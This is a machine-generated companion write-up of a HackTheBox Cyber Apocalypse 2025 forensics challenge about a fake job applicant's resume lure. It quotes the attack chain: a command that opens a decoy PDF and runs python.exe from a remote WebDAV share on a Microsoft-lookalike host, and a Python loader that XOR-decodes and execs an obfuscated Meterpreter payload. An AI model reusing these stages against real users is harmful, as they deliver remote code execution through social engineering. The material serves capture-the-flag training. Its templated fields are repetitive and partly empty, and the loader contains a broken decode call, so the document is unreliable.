# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9AF5B1646BD6BB08`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: forensics/A New Hire/Readme.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/A%20New%20Hire/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

A New Hire 20th February 2025 Prepared By: c4n0pus Challenge Author(s): c4n0pus Difficulty: Very Easy

## Concept

A New Hire 20th February 2025 Prepared By: c4n0pus Challenge Author(s): c4n0pus Difficulty: Very Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- N/A

## Tools

python, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** You can review his resume here:
storage.microsoftcloudservices.com:[PORT]/index.php

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** [System.Diagnostics.Process]::Start('msedge', 'http://storage.microsoftcloudservices.com:12345/3fe1690d955e8fd2a0b282501570e1f4/resumesS/resume_official.pdf')
\\storage.microsoftcloudservices.com@12345\3fe1690d955e8fd2a0b282501570e1f4\python312\python.exe \\storage.microsoftcloudservices.com@12345\3fe1690d955e8fd2a0b282501570e1f4\configs\client.py

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
import base64
key = base64.decode("SFRCezRQVF8yOF80bmRfbTFjcjBzMGZ0X3MzNHJjaD0xbjF0MTRsXzRjYzNzISF9Cg==")
data = base64.b64decode("c97FeXRj6jeG[REDACTED]")
meterpreter_data = bytes([data[i] ^ key[i % len(key)] for i in range(len(data))])
exec(__import__('zlib').decompress(meterpreter_data)[0])
```

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `forensics/A New Hire/Readme.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/A%20New%20Hire/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
